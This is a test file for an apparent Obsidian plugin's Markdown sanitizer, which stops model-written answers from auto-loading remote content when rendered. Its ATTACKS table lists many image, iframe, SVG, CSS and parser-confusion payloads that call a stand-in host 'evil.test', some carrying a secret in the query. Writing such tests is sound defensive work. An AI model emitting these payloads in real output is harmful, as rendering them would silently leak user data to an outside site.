// @vitest-environment jsdom
// What a model writes must not make the browser contact another site, or start a code-block
// processor, merely by being rendered. Checked against the real Markdown renderer.
import { beforeAll, describe, expect, it } from 'vitest';
import { Component, MarkdownPreviewRenderer, MarkdownRenderer } from '@obsidian';
import { BUILTIN_BLOCK_LANGUAGES } from './host';
import { isInternalDestination, MARKER, safeMarkdown, stripMarkers } from './safe-markdown';

const EVIL = 'evil.test';

beforeAll(() => {
  // jsdom never loads an image, so the renderer's "wait for the image" would only end by its time limit.
  Object.defineProperty(HTMLImageElement.prototype, 'complete', { configurable: true, get: () => true });
});

/** Renders an answer the way the pane does. */
async function render(markdown: string, processors: string[] = []): Promise<HTMLElement> {
  const el = document.body.appendChild(document.createElement('div'));
  await MarkdownRenderer.renderMarkdown(safeMarkdown(markdown, processors), el, '', new Component() as never);
  stripMarkers(el);
  return el;
}

/** Everything in rendered output that would be fetched without a click. */
function autoLoads(el: HTMLElement): string[] {
  const found: string[] = [];
  for (const node of Array.from(el.querySelectorAll('*'))) {
    const tag = node.tagName.toLowerCase();
    for (const name of ['src', 'srcset', 'poster', 'data', 'background']) {
      const value = node.getAttribute(name);
      if (value) found.push(`${tag}[${name}=${value}]`);
    }
    if (tag === 'image' || tag === 'use' || tag === 'link') found.push(`${tag}[href=${node.getAttribute('href') ?? node.getAttribute('xlink:href')}]`);
    if (['iframe', 'object', 'embed', 'video', 'audio', 'source', 'style', 'script', 'meta', 'base', 'form'].includes(tag)) found.push(tag);
    const style = node.getAttribute('style');
    if (style && /url\(/i.test(style)) found.push(`${tag}[style=${style}]`);
  }
  return found;
}

const ATTACKS: Record<string, string> = {
  'an inline image': `![x](http://${EVIL}/a.png?q=secret)`,
  'a protocol-relative image': `![x](//${EVIL}/a.png)`,
  'an image with an angle-bracket destination': `![x](<http://${EVIL}/a b.png>)`,
  'an image whose destination is on the next line': `![x](\nhttp://${EVIL}/a.png)`,
  'an image whose scheme is spelled with an entity': `![x](&#104;ttp://${EVIL}/a.png)`,
  'an image with a title': `![x](http://${EVIL}/a.png "title")`,
  'an image with a tab inside the scheme': `![x](<ht\ttp://${EVIL}/a.png>)`,
  'an image with a backslash start': `![x](/\\${EVIL}/a.png)`,
  'an image with nested brackets in its text': `![a [b] c](http://${EVIL}/a.png)`,
  'a reference-style image': `![x][ref]\n\n[ref]: http://${EVIL}/a.png`,
  'a shortcut reference image': `![x]\n\n[x]: http://${EVIL}/a.png`,
  'an image inside a link': `[![x](http://${EVIL}/a.png)](http://${EVIL}/)`,
  'an embed of an address': `![[http://${EVIL}/a.png]]`,
  'an img tag': `<img src="http://${EVIL}/a.png">`,
  'an img tag in upper case with odd spacing': `<IMG\n SRC=http://${EVIL}/a.png>`,
  'a style with a background image': `<div style="background:url(http://${EVIL}/a.png)">x</div>`,
  'an iframe': `<iframe src="http://${EVIL}/"></iframe>`,
  'a video with a poster': `<video poster="http://${EVIL}/a.png" src="http://${EVIL}/v.mp4"></video>`,
  'an svg image': `<svg><image href="http://${EVIL}/a.png"/></svg>`,
  'an image hidden behind an unbalanced code span and an autolink': `<http://a\`b> ![x](http://${EVIL}/a.png) \``,
  'an image after a comment that swallows a code fence': `%%\n\`\`\`\n%%\n![x](http://${EVIL}/a.png)\n\`\`\`\n`,
  'an image after a math block that swallows a code fence': `$$\n\`\`\`\n$$\n![x](http://${EVIL}/a.png)\n\`\`\`\n`,
  'an image after frontmatter that swallows a code fence': `---\n\`\`\`\n---\n![x](http://${EVIL}/a.png)\n\`\`\`\n`,
  'an image after a fence that its list item ends': `- item\n  \`\`\`\n  code\n![x](http://${EVIL}/a.png)`,
  'a math command with free CSS': `$\\style{background:url(http://${EVIL}/a.png)}{x}$`,
};

describe('safeMarkdown', () => {
  for (const [name, markdown] of Object.entries(ATTACKS)) {
    it(`renders ${name} without anything that loads by itself`, async () => {
      const el = await render(markdown);
      expect(autoLoads(el)).toEqual([]);
      // Nothing of the marker is left for the user to see or copy.
      expect(el.textContent).not.toContain(MARKER);
      expect(el.innerHTML).not.toContain(MARKER);
    });
  }

  it('keeps what an image was as a link the user can follow', async () => {
    const el = await render(`Look: ![a chart](http://${EVIL}/a.png)`);
    const link = el.querySelector('a') as HTMLAnchorElement;
    expect(link.getAttribute('href')).toBe(`http://${EVIL}/a.png`);
    expect(link.textContent).toBe('a chart');
    expect(el.textContent).toContain('Look: !');
  });

  it('shows raw HTML as the text the model wrote', async () => {
    const el = await render(`Use <img src="http://${EVIL}/a.png"> here.`);
    expect(el.textContent).toContain(`Use <img src="http://${EVIL}/a.png"> here.`);
  });

  it('leaves images and embeds of the vault, links and autolinks alone', () => {
    for (const markdown of [
      '![pic](Attachments/pixel.png)',
      '![pic|64](Attachments/pixel.png)',
      '![[Attachments/pixel.png|64]]',
      '![[Welcome#Heading]]',
      '[a link](https://example.com/page)',
      'See <https://example.com/page> and <mailto:someone@example.com>.',
      'A [[Welcome|wikilink]] and a #tag, 2 < 3 and a <- b.',
      '| a | b |\n|---|---|\n| 1 | 2 |',
    ]) {
      expect(safeMarkdown(markdown)).toBe(markdown);
    }
  });

  it('shows code exactly as written, in blocks and inline', async () => {
    const sample = `<div class="x">\n  ![alt](http://${EVIL}/a.png)\n  \\style{x}\n</div>`;
    const el = await render(`Inline \`<b>bold</b> ![i](http://${EVIL}/i.png)\` and a block:\n\n\`\`\`html\n${sample}\n\`\`\`\n`);
    expect(autoLoads(el)).toEqual([]);
    expect(el.querySelector('pre code')!.textContent!.replace(/\n$/, '')).toBe(sample);
    expect(el.querySelector('p code')!.textContent).toBe(`<b>bold</b> ![i](http://${EVIL}/i.png)`);
  });

  it('takes the language away from blocks a processor would take over, wherever the block sits', () => {
    const processors = ['mermaid', 'dataviewjs'];
    expect(safeMarkdown('```mermaid\ngraph TD; A-->B\n```', processors)).toBe('```\ngraph TD; A-->B\n```');
    expect(safeMarkdown('~~~DataviewJS\ndv.el("b", "x")\n~~~', processors)).toBe('~~~\ndv.el("b", "x")\n~~~');
    expect(safeMarkdown('> ```mermaid\n> graph TD\n> ```', processors)).toBe('> ```\n> graph TD\n> ```');
    expect(safeMarkdown('1. step\n   ``` mermaid extra\n   graph TD\n   ```', processors)).toBe('1. step\n   ```\n   graph TD\n   ```');
    // An info string that the parser would decode into any name goes as well.
    expect(safeMarkdown('```mer&#109;aid\ngraph TD\n```', processors)).toBe('```\ngraph TD\n```');
    // Languages that are only highlighted keep their name.
    expect(safeMarkdown('```ts\nconst a = 1;\n```', processors)).toBe('```ts\nconst a = 1;\n```');
  });

  it('does not hand a block to a processor a plugin registered', async () => {
    let calls = 0;
    // What `Plugin.registerMarkdownCodeBlockProcessor` does.
    const processor = MarkdownPreviewRenderer.createCodeBlockPostProcessor('agent-test-diagram', () => {
      calls++;
    });
    MarkdownPreviewRenderer.registerPostProcessor(processor);
    MarkdownPreviewRenderer.registerCodeBlockPostProcessor('agent-test-diagram', () => undefined);
    try {
      const source = '```agent-test-diagram\nA --> B\n```';
      const unsafe = document.body.appendChild(document.createElement('div'));
      await MarkdownRenderer.renderMarkdown(source, unsafe, '', new Component() as never);
      // The control: rendered as it is, the processor does get the block.
      expect(calls).toBe(1);
      const el = await render(source, Object.keys(MarkdownPreviewRenderer.codeBlockPostProcessors));
      expect(calls).toBe(1);
      expect(el.querySelector('pre code')!.textContent).toContain('A --> B');
    } finally {
      MarkdownPreviewRenderer.unregisterPostProcessor(processor);
      MarkdownPreviewRenderer.unregisterCodeBlockPostProcessor('agent-test-diagram');
    }
  });

  it('shows a diagram block as code instead of drawing it', async () => {
    const source = '```mermaid\ngraph TD; A-->B\n```';
    const el = await render(source, BUILTIN_BLOCK_LANGUAGES);
    expect(el.querySelector('.mermaid')).toBeNull();
    expect(el.querySelector('pre code')!.textContent).toContain('graph TD; A-->B');
  });

  it('is needed: without it the same text does put a remote image and a diagram on the page', async () => {
    const unsafe = document.body.appendChild(document.createElement('div'));
    await MarkdownRenderer.renderMarkdown(`![x](http://${EVIL}/a.png)\n\n\`\`\`mermaid\ngraph TD; A-->B\n\`\`\`\n`, unsafe, '', new Component() as never);
    expect(autoLoads(unsafe)).toEqual([`img[src=http://${EVIL}/a.png]`]);
    expect(unsafe.querySelector('.mermaid')).not.toBeNull();
  });

  it('removes a marker that is already in the text, so nothing can be smuggled past the clean-up', () => {
    expect(safeMarkdown(`a${MARKER}b`)).toBe('ab');
  });

  it('tells a path inside the vault from anything else', () => {
    for (const inside of ['Attachments/pixel.png', 'pic.png', 'Folder/Sub%20Folder/a.png', '../a.png']) expect(isInternalDestination(inside), inside).toBe(true);
    for (const outside of ['http://x/a.png', 'HTTPS://x/a.png', '//x/a.png', ' //x/a.png', '/\\x/a.png', 'data:image/png;base64,AAAA', '&#104;ttp://x', 'ht\ttp://x', '/\t/x/a.png', '']) {
      expect(isInternalDestination(outside), JSON.stringify(outside)).toBe(false);
    }
  });
});
